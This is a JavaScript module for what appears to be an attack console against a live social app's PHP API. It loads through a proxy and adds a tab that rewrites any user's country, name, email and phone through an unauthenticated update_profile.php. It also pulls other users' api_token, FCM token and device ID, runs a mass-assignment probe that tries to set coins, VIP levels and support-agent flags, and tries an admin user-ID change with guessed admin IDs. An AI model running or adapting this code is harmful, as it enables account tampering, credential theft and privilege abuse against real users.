/* ============================================================
   Account tab — update region (country) / profile of any user.
   POST /update_profile.php takes user_id + fields with NO auth.
   ============================================================ */

const COUNTRIES = [
  'Pakistan','India','Bangladesh','Saudi Arabia','United Arab Emirates','Qatar','Kuwait','Oman','Bahrain',
  'Egypt','Turkey','Iraq','Iran','Jordan','Lebanon','Syria','Yemen','Palestine','Israel','Afghanistan',
  'Indonesia','Malaysia','Philippines','Thailand','Vietnam','Singapore','Sri Lanka','Nepal','Bhutan','Maldives',
  'China','Japan','South Korea','North Korea','Taiwan','Hong Kong','Mongolia','Kazakhstan','Uzbekistan',
  'Kyrgyzstan','Tajikistan','Turkmenistan','Azerbaijan','Armenia','Georgia','Russia','Ukraine','Belarus',
  'Poland','Germany','France','Spain','Portugal','Italy','Netherlands','Belgium','Switzerland','Austria',
  'Sweden','Norway','Denmark','Finland','Iceland','Ireland','United Kingdom','Greece','Romania','Bulgaria',
  'Hungary','Czech Republic','Slovakia','Serbia','Croatia','Slovenia','Bosnia and Herzegovina','Albania',
  'North Macedonia','Montenegro','Moldova','Lithuania','Latvia','Estonia','Cyprus','Malta','Luxembourg',
  'United States','Canada','Mexico','Guatemala','Honduras','El Salvador','Nicaragua','Costa Rica','Panama',
  'Cuba','Jamaica','Haiti','Dominican Republic','Puerto Rico','Trinidad and Tobago','Bahamas','Barbados',
  'Brazil','Argentina','Chile','Peru','Colombia','Venezuela','Ecuador','Bolivia','Paraguay','Uruguay',
  'Guyana','Suriname','Nicaragua','Belize',
  'Nigeria','Ghana','Kenya','Tanzania','Uganda','Ethiopia','Somalia','Sudan','South Sudan','Libya','Tunisia',
  'Algeria','Morocco','Senegal','Ivory Coast','Cameroon','Chad','Niger','Mali','Burkina Faso','Guinea',
  'Sierra Leone','Liberia','Togo','Benin','Gabon','Congo','DR Congo','Angola','Zambia','Zimbabwe','Mozambique',
  'Malawi','Namibia','Botswana','South Africa','Lesotho','Eswatini','Madagascar','Mauritius','Rwanda','Burundi',
  'Australia','New Zealand','Fiji','Papua New Guinea','Samoa','Tonga','Vanuatu','Solomon Islands',
  'Global'
];

function acctView() {
  const opts = COUNTRIES.map(c => `<option value="${c}">${c}</option>`).join('');
  return `
  <div class="view" id="view_account">
    <h2>Account &amp; Region</h2>
    <p class="sub">Change the <b>country / region</b> and basic profile of any account.
    <code>update_profile.php</code> takes <code>user_id</code> + fields with <b>no authentication</b>.</p>

    <div class="cards">
      <div class="card">
        <h3><span class="card-title-left">Select account</span> <span class="chip err">no auth</span></h3>
        <div class="row">
          <div><label>user_id</label><input id="ac_uid" value="90099450"></div>
          <div><label>quick presets</label>
            <div style="display:flex;gap:6px;flex-wrap:wrap;">
              <button class="secondary" style="padding:6px 10px;font-size:11.5px;" onclick="document.getElementById('ac_uid').value='90099450';acctLoad()">90099450</button>
              <button class="secondary" style="padding:6px 10px;font-size:11.5px;" onclick="document.getElementById('ac_uid').value='70036713';acctLoad()">70036713</button>
            </div>
          </div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button onclick="acctLoad()">Load current profile</button>
        </div>
        ${outH('ac_load')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Update region / profile</span> <span class="chip warn">write</span></h3>
        <label>Country / region</label>
        <select id="ac_country">${opts}</select>
        <div class="row" style="margin-top:8px;">
          <div><label>name</label><input id="ac_name" placeholder="display name (optional)"></div>
          <div><label>username</label><input id="ac_username" placeholder="username (optional)"></div>
          <div><label>email</label><input id="ac_email" placeholder="email (optional)"></div>
          <div><label>phone</label><input id="ac_phone" placeholder="phone (optional)"></div>
          <div><label>gender</label>
            <select id="ac_gender"><option value="">— keep —</option><option>Boy</option><option>Girl</option></select>
          </div>
          <div><label>date of birth</label><input id="ac_dob" type="date"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:8px;">
          <button class="danger" onclick="acctUpdate()">Update account</button>
          <button class="secondary" onclick="acctRegionOnly()">Change region only</button>
        </div>
        <p class="desc" style="margin-top:6px;">Only <code>country</code>, <code>name</code>, <code>username</code>, <code>email</code>, <code>phone</code>, <code>gender</code>, <code>dob</code> are honoured
        (<code>region</code>, <code>country_code</code>, <code>timezone</code> are ignored by the API).</p>
        ${outH('ac_save')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Change user ID (unique_user_id)</span> <span class="chip warn">staff only</span></h3>
        <p class="desc">Endpoint <code>Admin_Change_User_ID_API.php</code> exists but enforces a staff role -
        <code>admin_id=1/2/3</code> and <code>actor_user_id</code> are all rejected with <b>403 "Staff role required"</b>.
        <code>update_profile.php</code> ignores <code>unique_user_id</code> / <code>old_user_id</code>.</p>
        <div class="row">
          <div><label>admin_id / actor</label><input id="ac_admin" value="1"></div>
          <div><label>user_id</label><input id="ac_id_user" value="90099450"></div>
          <div><label>new_unique_id</label><input id="ac_new_id" value="60080091"></div>
        </div>
        <button class="secondary" onclick="acctChangeId()">Try change user ID</button>
        ${outH('ac_id')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Sensitive data leak (any user_id)</span> <span class="chip err">NO AUTH</span></h3>
        <p class="desc"><code>get_user_details.php?user_id=…</code> and the <code>update_profile</code> response return the
        full user object for <b>any</b> account, including <code>api_token</code> (the per-user credential),
        <code>fcm_token</code> and <code>last_device_id</code>.</p>
        <div class="row">
          <div><label>user_id</label><input id="ac_leak_uid" value="70036713"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="danger" onclick="acctLeak()">Fetch leaked fields</button>
          <button class="secondary" onclick="acctLeakFull()">Show full object</button>
        </div>
        ${outH('ac_leak')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Mass-assignment probe</span> <span class="chip warn">write</span></h3>
        <p class="desc">Sends privileged fields through <code>update_profile.php</code> and shows which ones the server
        actually accepted (before → after). Safe values are used; <b>gold/diamonds/vip are expected to be ignored</b>.</p>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="secondary" onclick="acctMassAssign()">Run probe</button>
        </div>
        ${outH('ac_mass')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Region presets</span> <span class="chip info">one click</span></h3>
        <p class="desc">Sets the country for the account above — useful for testing country-scoped rooms, broadcasts and leaderboards.</p>
        <div style="display:flex;gap:6px;flex-wrap:wrap;">
          ${['Pakistan','India','Saudi Arabia','United Arab Emirates','Bangladesh','Egypt','Turkey','Indonesia','United States','United Kingdom'].map(c =>
            `<button class="secondary" style="padding:5px 9px;font-size:11.5px;" onclick="acctSetCountry('${c}')">${c}</button>`).join('')}
        </div>
        ${outH('ac_preset')}
      </div>
    </div>
  </div>`;
}

function acctMount() {
  if (document.getElementById('view_account')) return;
  const bar = document.getElementById('tabbar');
  const views = document.getElementById('views');
  if (!bar || !views || !document.getElementById('view_sql')) return;
  views.insertAdjacentHTML('beforeend', acctView());
  const b = document.createElement('button');
  b.className = 'tab';
  b.dataset.tab = 'account';
  b.textContent = '👤 Account & Region';
  b.onclick = () => switchTab('account');
  bar.appendChild(b);
}

function acctOut(id, html) {
  const el = document.getElementById(id);
  if (el) el.innerHTML = html;
}

async function acctProxy(path, body) {
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ path, method: 'POST', auth: 'none', body }),
  });
  const raw = await r.text();
  let parsed = raw; try { parsed = JSON.parse(raw); } catch (e) {}
  return { status: r.status, ok: r.ok, raw, body: parsed };
}

async function acctLoad() {
  const uid = (document.getElementById('ac_uid') || {}).value || '';
  acctOut('out_ac_load', '<div class="status info"><span class="dot"></span>Loading…</div>');
  const r = await acctProxy('update_profile.php', 'user_id=' + encodeURIComponent(uid));
  let u = r.body && r.body.user;
  if (!u) {
    const q = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
      body: JSON.stringify({ path:'get_user_details.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'static' }) });
    const raw = await q.text();
    try { const d = JSON.parse(raw); u = d.user || (d.users || [])[0]; } catch (e) {}
  }
  if (u) {
    const sel = document.getElementById('ac_country');
    if (u.country) { sel.value = u.country; if (sel.value !== u.country) sel.selectedIndex = -1; }
    document.getElementById('ac_name').value = u.name || '';
    const uname = document.getElementById('ac_username'); if (uname) uname.value = u.username || '';
    const em = document.getElementById('ac_email'); if (em) em.value = u.email || '';
    const ph = document.getElementById('ac_phone'); if (ph) ph.value = u.phone || '';
    if (u.gender) document.getElementById('ac_gender').value = u.gender;
    if (u.dob && /^\d{4}-\d{2}-\d{2}/.test(u.dob)) document.getElementById('ac_dob').value = u.dob.slice(0, 10);
  }
  renderApiResponse('out_ac_load', r, {
    note: u ? ((u.username || '') + ' · country: ' + (u.country || 'none')) : ((r.body && r.body.message) || 'failed'),
  });
}

function acctBody(includeProfile) {
  const uid = (document.getElementById('ac_uid') || {}).value || '';
  const country = (document.getElementById('ac_country') || {}).value || '';
  const parts = ['user_id=' + encodeURIComponent(uid)];
  if (country) parts.push('country=' + encodeURIComponent(country));
  if (includeProfile) {
    const name = (document.getElementById('ac_name') || {}).value || '';
    const username = (document.getElementById('ac_username') || {}).value || '';
    if (username) parts.push('username=' + encodeURIComponent(username));
    const email = (document.getElementById('ac_email') || {}).value || '';
    const phone = (document.getElementById('ac_phone') || {}).value || '';
    if (email) parts.push('email=' + encodeURIComponent(email));
    if (phone) parts.push('phone=' + encodeURIComponent(phone));
    const gender = (document.getElementById('ac_gender') || {}).value || '';
    const dob = (document.getElementById('ac_dob') || {}).value || '';
    if (name) parts.push('name=' + encodeURIComponent(name));
    if (gender) parts.push('gender=' + encodeURIComponent(gender));
    if (dob) parts.push('dob=' + encodeURIComponent(dob));
  }
  return parts.join('&');
}

async function acctUpdate() {
  const before = (document.getElementById('ac_country') || {}).value;
  const r = await acctProxy('update_profile.php', acctBody(true));
  const u = r.body && r.body.user;
  renderApiResponse('out_ac_save', r, {
    note: u ? ('now country: ' + (u.country || '') + ', name: ' + (u.name || '')) : ((r.body && r.body.message) || 'failed'),
  });
}

async function acctRegionOnly() {
  const r = await acctProxy('update_profile.php', acctBody(false));
  const u = r.body && r.body.user;
  renderApiResponse('out_ac_save', r, {
    note: u ? ('region set to ' + (u.country || '')) : ((r.body && r.body.message) || 'failed'),
  });
}

async function acctSetCountry(c) {
  document.getElementById('ac_country').value = c;
  const r = await acctProxy('update_profile.php', acctBody(false));
  const u = r.body && r.body.user;
  acctOut('out_ac_preset',
    '<div class="status ' + (u ? 'ok' : 'err') + '"><span class="dot"></span>' +
    (u ? 'user ' + esc(document.getElementById('ac_uid').value) + ' → <b>' + esc(u.country) + '</b>' : 'failed: ' + esc((r.body && r.body.message) || '')) + '</div>');
}


const SENSITIVE = ['id','unique_user_id','username','name','country','api_token','fcm_token','last_device_id',
  'gold_coins','diamond_coins','vip_level','svip_level','svip_score','wealth_level','is_verified','is_banned',
  'anti_ban','merchant','host','is_customer_support_agent','seller_status','merchant_coins','exchange_balance'];

async function acctFetchUser(uid) {
  const r = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
    body: JSON.stringify({ path:'get_user_details.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'static' }) });
  const raw = await r.text();
  let d = {}; try { d = JSON.parse(raw); } catch (e) {}
  return { status: r.status, raw, user: d.user || null };
}

async function acctLeak() {
  const uid = (document.getElementById('ac_leak_uid') || {}).value || '';
  acctOut('out_ac_leak', '<div class="status info"><span class="dot"></span>Fetching…</div>');
  const r = await acctFetchUser(uid);
  const u = r.user;
  if (!u) { acctOut('out_ac_leak', '<div class="status err"><span class="dot"></span>No user returned (HTTP ' + r.status + ')</div>'); return; }
  const hi = new Set(['api_token','fcm_token','last_device_id']);
  const rows = SENSITIVE.filter(k => u[k] !== undefined).map(k =>
    '<tr><td><b>' + esc(k) + '</b></td><td style="word-break:break-all;' + (hi.has(k) ? 'color:#f0736b;font-weight:700;' : '') + '">' +
    esc(String(u[k] === null ? '—' : u[k])) + '</td></tr>').join('');
  acctOut('out_ac_leak',
    '<div class="status ok"><span class="dot"></span>HTTP ' + r.status + ' — user ' + esc(u.unique_user_id || u.id) + '</div>' +
    '<table class="table"><thead><tr><th>field</th><th>value</th></tr></thead><tbody>' + rows + '</tbody></table>' +
    '<p class="desc">Red rows are credentials. <code>api_token</code> authenticates user actions; treat it as a password.</p>');
}

async function acctLeakFull() {
  const uid = (document.getElementById('ac_leak_uid') || {}).value || '';
  const r = await acctFetchUser(uid);
  let leaked = r.raw;
  try { leaked = JSON.parse(r.raw); } catch (e) {}
  renderApiResponse('out_ac_leak', { status: r.status, ok: r.status === 200, body: leaked, raw: r.raw });
}

async function acctMassAssign() {
  const uid = (document.getElementById('ac_uid') || {}).value || '';
  acctOut('out_ac_mass', '<div class="status info"><span class="dot"></span>Reading current values…</div>');
  const before = (await acctFetchUser(uid)).user || {};
  const payload = [
    'user_id=' + encodeURIComponent(uid),
    'gold_coins=12345', 'diamond_coins=77', 'vip_level=9', 'svip_level=5', 'svip_score=999999',
    'wealth_level=99', 'is_verified=1', 'merchant=1', 'anti_ban=1', 'host=1', 'is_customer_support_agent=1',
  ].join('&');
  const r = await acctProxy('update_profile.php', payload);
  const after = (r.body && r.body.user) || {};
  const keys = ['gold_coins','diamond_coins','vip_level','svip_level','svip_score','wealth_level','is_verified','merchant','anti_ban','host','is_customer_support_agent'];
  const rows = keys.map(k => {
    const b = before[k], a = after[k];
    const norm = v => (v !== null && v !== '' && !isNaN(Number(v))) ? Number(v).toFixed(4) : String(v);
    const changed = norm(b) !== norm(a);
    return '<tr><td>' + esc(k) + '</td><td>' + esc(String(b)) + '</td><td>' + esc(String(a)) +
      '</td><td>' + (changed ? '<span class="chip err">CHANGED</span>' : '<span class="chip info">ignored</span>') + '</td></tr>';
  }).join('');
  acctOut('out_ac_mass',
    '<div class="status ok"><span class="dot"></span>HTTP ' + r.status + ' — mass-assignment result</div>' +
    '<table class="table"><thead><tr><th>field</th><th>before</th><th>after</th><th>result</th></tr></thead><tbody>' + rows + '</tbody></table>' +
    '<p class="desc">Only fields marked CHANGED are mass-assignable through <code>update_profile.php</code>.</p>');
}

async function acctChangeId() {
  const body = [
    'admin_id=' + encodeURIComponent((document.getElementById('ac_admin') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ac_id_user') || {}).value || ''),
    'new_unique_id=' + encodeURIComponent((document.getElementById('ac_new_id') || {}).value || ''),
  ].join('&');
  const r = await acctProxy('Admin_Change_User_ID_API.php', body);
  renderApiResponse('out_ac_id', r);
}

(function () {
  let ticks = 0;
  const t = setInterval(() => {
    try { if (document.getElementById('view_sql')) acctMount(); } catch (e) {}
    if (++ticks > 100) clearInterval(t);
  }, 150);
})();
